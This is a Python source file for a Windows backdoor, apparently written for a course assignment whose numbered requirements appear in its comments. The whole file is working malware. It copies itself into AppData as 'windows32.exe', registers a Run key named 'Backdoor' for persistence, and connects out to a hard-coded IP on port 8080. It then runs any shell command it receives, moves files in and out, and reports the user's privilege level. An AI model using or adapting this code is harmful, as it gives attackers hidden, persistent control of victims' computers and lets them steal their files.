import socket
import subprocess
import os
import sys
import shutil
import ctypes  # Required for privilege check


def registry():
    location = os.environ['appdata'] + r'\windows32.exe'
    if not os.path.exists(location):
        try:
            shutil.copyfile(sys.executable, location)
            subprocess.call(
                r'reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v Backdoor /t REG_SZ /d "' + location + '"',
                shell=True)
        except:
            pass

def check_admin():
    """Requirement 4: Determine Administrator vs Standard User """
    try:
        is_admin = ctypes.windll.shell32.IsUserAnAdmin() != 0
        return "Administrator" if is_admin else "Standard User"
    except:
        return "Check Failed"


def letGrab(mySocket, path):
    """Requirement 6: Grab Files from Target [cite: 33, 34]"""
    if os.path.exists(path):
        with open(path, 'rb') as f:
            packet = f.read(5000)
            while len(packet) > 0:
                mySocket.send(packet)
                packet = f.read(5000)
        mySocket.send('DONE'.encode())
    else:
        mySocket.send('File not found'.encode())


def letSend(mySocket, path, fileName):
    """Requirement 5: Send Files to Target [cite: 31, 32]"""
    full_path = os.path.join(path, fileName)
    with open(full_path, 'wb') as f:
        while True:
            bits = mySocket.recv(5000)
            if bits.endswith('DONE'.encode()):
                f.write(bits[:-4])
                break
            if 'File not found'.encode() in bits:
                break
            f.write(bits)


def connect():
    registry()
    mySocket = socket.socket()

    # Update this to your server's IP
    server_ip = "192.168.220.128"
    try:
        mySocket.connect((server_ip, 8080))
    except:
        return

    while True:
        try:
            command = mySocket.recv(5000).decode()

            if 'terminate' in command:
                mySocket.close()
                break

            elif 'whoami /priv' in command:
                # Requirement 4: Privilege Check [cite: 45]
                mySocket.send(check_admin().encode())

            elif 'ls' in command:
                # Requirement 3: List files/folders
                files = os.listdir('.')
                mySocket.send("\n".join(files).encode())

            elif 'grab' in command:
                _, path = command.split("*")
                letGrab(mySocket, path)

            elif 'send' in command:
                _, path, fileName = command.split("*")
                letSend(mySocket, path, fileName)

            elif 'cd' in command:
                # Requirement 3: Navigate directories [cite: 24, 25]
                try:
                    _, directory = command.split(" ", 1)
                    os.chdir(directory)
                    mySocket.send(f"[+] CWD: {os.getcwd()}".encode())
                except Exception as e:
                    mySocket.send(str(e).encode())

            else:
                # Requirement 1: Shell Command Execution [cite: 19, 20]
                CMD = subprocess.Popen(command, shell=True, stdin=subprocess.PIPE,
                                       stdout=subprocess.PIPE, stderr=subprocess.PIPE)
                output = CMD.stdout.read() + CMD.stderr.read()
                mySocket.send(output if output else b"Command executed.")
        except:
            break


def main():
    connect()


if __name__ == "__main__":
    main()
